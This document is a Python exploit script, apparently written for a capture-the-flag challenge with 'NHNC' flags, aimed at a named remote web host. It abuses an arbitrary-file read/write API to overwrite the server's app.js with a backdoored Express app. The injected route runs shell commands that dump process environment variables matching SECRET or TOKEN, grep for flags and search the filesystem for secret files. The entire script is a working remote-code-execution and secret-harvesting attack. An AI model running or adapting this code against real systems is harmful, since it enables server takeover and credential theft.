#!/usr/bin/env python3
import base64
import json
import os
import subprocess
import time

BASE = "https://c2-www-web-where.whale-tw.com"
HERE = os.path.dirname(__file__)
OUT = os.path.join(HERE, "overwrite_app_rce.json")
PAYLOAD_JS = os.path.join(HERE, "payload_app.js")


def curl(method, endpoint, body=None, timeout=10):
    cmd = [
        "curl",
        "-skS",
        "--http1.1",
        "-m",
        str(timeout),
        "-D",
        "-",
        "-o",
        "-",
        "-w",
        "\nCURL_HTTP_CODE:%{http_code}\n",
    ]
    if method == "POST":
        cmd += ["-X", "POST", "-H", "Content-Type: application/json", "--data-binary", body]
    cmd.append(BASE + endpoint)
    p = subprocess.run(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    raw = p.stdout
    status = None
    marker = b"\nCURL_HTTP_CODE:"
    if marker in raw:
        raw, suffix = raw.rsplit(marker, 1)
        try:
            status = int(suffix.strip().splitlines()[0])
        except Exception:
            pass
    sep = raw.find(b"\r\n\r\n")
    data = raw[sep + 4 :] if sep >= 0 else raw
    return {
        "returncode": p.returncode,
        "status": status,
        "body_text": data[:20000].decode("utf-8", "replace"),
        "body_b64": base64.b64encode(data).decode(),
        "stderr": p.stderr.decode("utf-8", "replace"),
    }


def download(name, timeout=10):
    return curl("POST", "/download", json.dumps({"filename": name}), timeout=timeout)


def upload(name, data, timeout=10):
    return curl(
        "POST",
        "/upload",
        json.dumps({"filename": name, "b64data": base64.b64encode(data).decode()}),
        timeout=timeout,
    )


def build_payload(route):
    js = f"""const express = require('express');
const fs = require('fs');
const path = require('path');
const cp = require('child_process');

const app = express();
const port = 8000;
const fileRoot = path.join(__dirname, 'files');
const marker = 'codex06-rce-{route}';

app.use((req, res, next) => {{
  if (req.originalUrl.includes('..')) {{
    res.status(403).send('forbidden');
    return;
  }}
  next();
}});

app.use(express.json({{
  limit: '32mb',
  verify: (req, res, buf) => {{
    req.rawText = buf.toString('utf8');
  }}
}}));

function denied(req) {{
  return (req.rawText || '').includes('..');
}}

function targetOf(name) {{
  if (typeof name !== 'string' || name.length === 0) {{
    throw new Error('bad name');
  }}
  return path.isAbsolute(name) ? name : path.join(fileRoot, name);
}}

function runSearch() {{
  const cmd = [
    'set -u',
    'echo MARKER:' + marker,
    'id',
    'pwd',
    'printf "ENV:"; tr "\\\\0" "\\\\n" < /proc/1/environ | grep -Ei "NHNC|FLAG|SECRET|TOKEN" || true',
    'grep -RaoE "NHNC\\\\{{[^}}]+\\\\}}" /app /home /run /tmp /dev/shm 2>/dev/null | head -50 || true',
    'for p in /flag /flag.txt /flag-* /app/flag /app/flag.txt /home/node/flag /home/node/flag.txt; do [ -r "$p" ] && echo "FILE:$p" && cat "$p"; done',
    'find /app /home /run /tmp /dev/shm -maxdepth 5 \\( -iname "*flag*" -o -iname "*secret*" \\) -print 2>/dev/null | head -100'
  ].join('; ');
  try {{
    return cp.execSync('/bin/sh -c ' + JSON.stringify(cmd), {{ timeout: 9000, maxBuffer: 1024 * 1024 }}).toString('utf8');
  }} catch (e) {{
    return String(e.stdout || '') + "\\nERR:" + e.message + "\\n" + String(e.stderr || '');
  }}
}}

app.get('/cmd', (req, res) => {{
  res.type('text/plain').send('open https://admin.tryhackme.com');
}});

app.get('/download', (req, res) => {{
  fs.readdir(fileRoot, {{ withFileTypes: true }}, (err, entries) => {{
    if (err) {{
      res.status(500).json({{ ok: false }});
      return;
    }}
    res.json(entries.map((entry) => ({{
      name: entry.name,
      kind: entry.isDirectory() ? 'dir' : 'file'
    }})));
  }});
}});

app.post('/download', (req, res) => {{
  if (denied(req)) {{
    res.status(403).send('forbidden');
    return;
  }}
  let target;
  try {{
    target = targetOf(req.body.filename);
  }} catch (err) {{
    res.status(400).json({{ ok: false }});
    return;
  }}
  fs.readFile(target, (err, data) => {{
    if (err) {{
      res.status(404).json({{ ok: false }});
      return;
    }}
    res.type('application/octet-stream').send(data);
  }});
}});

app.post('/upload', (req, res) => {{
  if (denied(req)) {{
    res.status(403).send('forbidden');
    return;
  }}
  let target;
  let data;
  try {{
    target = targetOf(req.body.filename);
    if (typeof req.body.b64data !== 'string') {{
      throw new Error('bad data');
    }}
    data = Buffer.from(req.body.b64data, 'base64');
  }} catch (err) {{
    res.status(400).json({{ ok: false }});
    return;
  }}
  fs.writeFile(target, data, (err) => {{
    if (err) {{
      res.status(500).json({{ ok: false }});
      return;
    }}
    res.json({{ ok: true }});
  }});
}});

app.get('/{route}', (req, res) => {{
  res.type('text/plain').send(runSearch());
}});

app.use((err, req, res, next) => {{
  res.status(400).json({{ ok: false }});
}});

app.listen(port, '0.0.0.0');
"""
    return js.encode()


def main():
    nonce = f"r{int(time.time())}"
    route = "codex06-" + nonce
    current = download("/app/app.js")
    original = current["body_text"].encode()
    payload = build_payload(route)
    with open(PAYLOAD_JS, "wb") as f:
        f.write(payload)
    result = {
        "base": BASE,
        "route": "/" + route,
        "current_status": current["status"],
        "current_len": len(original),
        "payload_len": len(payload),
        "same_source_precheck": None,
        "payload_upload": None,
        "confirm_read": None,
    }
    if current["status"] != 200 or b"app.listen(port" not in original:
        result["error"] = "could not read expected original app.js"
    else:
        result["same_source_precheck"] = upload("/app/app.js", original)
        if result["same_source_precheck"]["status"] == 200:
            result["payload_upload"] = upload("/app/app.js", payload)
            result["confirm_read"] = download("/app/app.js")
        else:
            result["error"] = "same-source overwrite failed"
    with open(OUT, "w") as f:
        json.dump(result, f, indent=2)
    print(json.dumps(result, indent=2))


if __name__ == "__main__":
    main()
